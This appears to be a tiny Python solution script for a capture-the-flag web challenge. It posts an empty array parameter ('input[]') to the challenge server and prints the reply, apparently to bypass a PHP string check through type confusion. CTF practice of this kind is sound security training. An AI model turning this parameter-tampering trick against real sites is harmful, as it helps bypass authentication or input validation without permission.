import requests

url = 'http://soundofsilence.challs.olicyber.it/'
data = {'input[]' : ''}

x = requests.post(url, data=data)

print(x.text)